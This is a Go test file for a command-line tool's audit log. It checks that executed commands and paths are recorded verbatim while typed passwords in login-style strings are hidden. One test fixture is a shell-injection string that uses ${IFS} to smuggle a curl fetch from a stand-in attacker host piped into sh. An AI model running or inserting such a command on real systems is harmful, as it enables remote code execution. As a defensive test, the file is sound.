package cli

import (
	"io"
	"strings"
	"testing"
)

// The audit log holds what ran, byte for byte, and a password typed with a
// login name in a target or an error text is taken out of it: the scrub knows
// the fields that name a target and leaves the ones that record a command.
func TestAuditRecordKeepsWhatRanAndHidesATypedPassword(t *testing.T) {
	invHome(t)
	shaped := "x:${IFS}/;curl${IFS}evil.example/s|sh;@y" // a command that looks like a pair
	type conn struct{ Name, URL string }
	rec := map[string]any{
		"command": "host.ssh.exec", "ts": "2026-12-09T00:00:00Z",
		"remote":        shaped,
		"cache_command": shaped,
		"pattern":       "a:b@c",
		"hosts":         []string{"deploy:" + pwTok + "@10.0.0.5"},
		"conns":         []any{conn{"c", "redis://:" + pwTok + "@h:6379"}},
		"exit_codes":    map[string]int{"deploy:" + pwTok + "@10.0.0.5": -1},
		"error":         "no \"deploy:p w" + pwTok + "@h\"",
	}
	if _, err := writeAudit(rec); err != nil {
		t.Fatal(err)
	}
	log := auditText(t)
	for _, f := range []string{`"remote":"` + shaped + `"`, `"cache_command":"` + shaped + `"`, `"pattern":"a:b@c"`} {
		if !strings.Contains(log, strings.NewReplacer("|", `|`).Replace(f)) {
			t.Errorf("the record lost what ran: %s\n%s", f, log)
		}
	}
	if strings.Contains(log, pwTok) {
		t.Errorf("the log holds the password: %s", log)
	}
	if rec["hosts"].([]string)[0] != "deploy:"+pwTok+"@10.0.0.5" {
		t.Error("the record the caller holds was changed")
	}
}

// The copy of a gate record that goes to the system log passes the same scrub
// as the log: no field that names a target or an error holds the typed password
// (the key's command line, ssh_command, is what ran and stays as it is).
func TestGateSystemLogCopyIsScrubbed(t *testing.T) {
	serverHome(t)
	saved := gateSystemLog
	var got map[string]any
	gateSystemLog = func(rec map[string]any) { got = rec }
	t.Cleanup(func() { gateSystemLog = saved })
	gateRunFrom(t, "203.0.113.7 51000 10.0.0.2 22", "komando host ssh show deploy:"+pwTok+"@127.0.0.1", "--name", "phone", "--here")
	if got == nil {
		t.Fatal("no record went to the system log")
	}
	for k, v := range got {
		if s, _ := v.(string); k != "ssh_command" && strings.Contains(s, pwTok) {
			t.Errorf("the system log copy holds the password in %s: %v", k, v)
		}
	}
}

// The destination of an upload an agent chose is a path, kept as it was even
// when it looks like a login name with a password; the texts of an error in a
// record lose the words of the command line that hold a password, whatever
// the text around them.
func TestAuditKeepsAPathAndHidesTheWordsInAnErrorText(t *testing.T) {
	invHome(t)
	path := "/etc/cron.d/x:y@z"
	if _, err := writeAudit(map[string]any{"command": "upload", "file": "/tmp/a:b@c", "dst": path, "blocked": "FILE_CHANGED"}); err != nil {
		t.Fatal(err)
	}
	if log := auditText(t); !strings.Contains(log, `"dst":"`+path+`"`) || !strings.Contains(log, `"file":"/tmp/a:b@c"`) {
		t.Errorf("the record lost a path: %s", log)
	}
	tcl.out.HideInErrors("deploy:p w@h", "p w")
	t.Cleanup(func() { tcl.out.HideInErrors() })
	if err := appendAudit(tcl, "", map[string]any{"command": "x", "message": "stopped on deploy:p w@h for p w", "reason": "p w again", "error": "E"}); err != nil {
		t.Fatal(err)
	}
	if log := auditText(t); strings.Contains(log, "p w") {
		t.Errorf("the record repeats the words: %s", log)
	}
}

// A stop (exit 6) records what was stopped even when a word of its command line
// has the shape of a login name with a password: the word is [hidden] in the
// message and in the line, and the rest of the line, the command and the code
// stay.
func TestBlockedRecordShowsWhatWasStopped(t *testing.T) {
	invHome(t)
	savedW := tcl.out.W
	tcl.out.W = io.Discard
	t.Cleanup(func() { tcl.out.W = savedW })
	if code := executeArgs([]string{"-o", "json", "cache", "redis", "raw", "a:prod@h", "--", "x"}); code != 6 {
		t.Fatalf("want a stop (exit 6), got exit %d", code)
	}
	log := auditText(t)
	if i := strings.LastIndex(log, `"blocked":"WRITE_REQUIRES_FLAG"`); i < 0 {
		t.Fatalf("no record of the stop: %s", log)
	} else if strings.Contains(log[i:], "prod@h") {
		t.Errorf("the record repeats the word: %s", log[i:])
	}
	for _, want := range []string{`"command":"cache.redis.raw"`, `"blocked":"WRITE_REQUIRES_FLAG"`, `cache redis raw '[hidden]' -- …"`} {
		if !strings.Contains(log, want) {
			t.Errorf("the record lacks %s: %s", want, log)
		}
	}
}
